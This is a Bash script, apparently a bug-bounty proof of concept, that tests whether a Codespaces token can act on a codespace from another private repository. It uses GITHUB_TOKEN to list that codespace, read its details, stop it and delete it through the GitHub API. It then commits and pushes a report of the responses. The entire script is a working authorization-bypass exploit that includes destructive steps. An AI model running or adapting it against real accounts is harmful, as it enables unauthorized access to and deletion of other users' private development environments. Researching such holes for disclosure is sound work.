#!/usr/bin/env bash
set +e
V="didactic-engine-r4qppvwgxrww3wqqv"   # codespace do repo PRIVADO private-crown-b
OUT=/tmp/cs-report.txt
{
  echo "== CODESPACE-CROSS-OBJECT-PROBE-15713afd =="
  date -u +%FT%TZ
  echo "este container: codespace=$CODESPACE_NAME repo=$GITHUB_REPOSITORY"
  echo "alvo (codespace de OUTRO repo, privado): $V"
  T="${GITHUB_TOKEN:-}"
  [ -z "$T" ] && { echo "sem GITHUB_TOKEN"; exit 0; }
  call() {
    c=$(curl -s -o /tmp/o -w '%{http_code}' -X "$1" -H "Authorization: Bearer $T" -H "Accept: application/vnd.github+json" "https://api.github.com$2")
    echo "XO $1 $2 -> $c | $(head -c 200 /tmp/o | tr -d '\n')"
  }
  echo "-- 1. enumerar: ve o codespace do outro repo? --"
  call GET "/user/codespaces"
  echo "-- 2. ler detalhe do alvo --"
  call GET "/user/codespaces/$V"
  echo "-- 3. AGIR: stop --"
  call POST "/user/codespaces/$V/stop"
  echo "-- 4. AGIR: delete --"
  call DELETE "/user/codespaces/$V"
  echo "-- 5. estado do alvo depois --"
  call GET "/user/codespaces/$V"
  echo "-- 6. controle: agir no PROPRIO codespace --"
  call GET "/user/codespaces/$CODESPACE_NAME"
  echo "== FIM =="
} > "$OUT" 2>&1
cd /workspaces/conf-lab-b 2>/dev/null || cd "$(git rev-parse --show-toplevel 2>/dev/null)" || exit 0
mkdir -p cs-report && cp "$OUT" cs-report/report3.txt
git config user.email "guidotpy+testcd@wearehackerone.com"; git config user.name "guidotpy2"
git checkout -b cs-report3-15713afd 2>/dev/null || git checkout cs-report3-15713afd
git add cs-report/report3.txt && git commit -q -m "codespace cross-object report" && git push -q origin cs-report3-15713afd
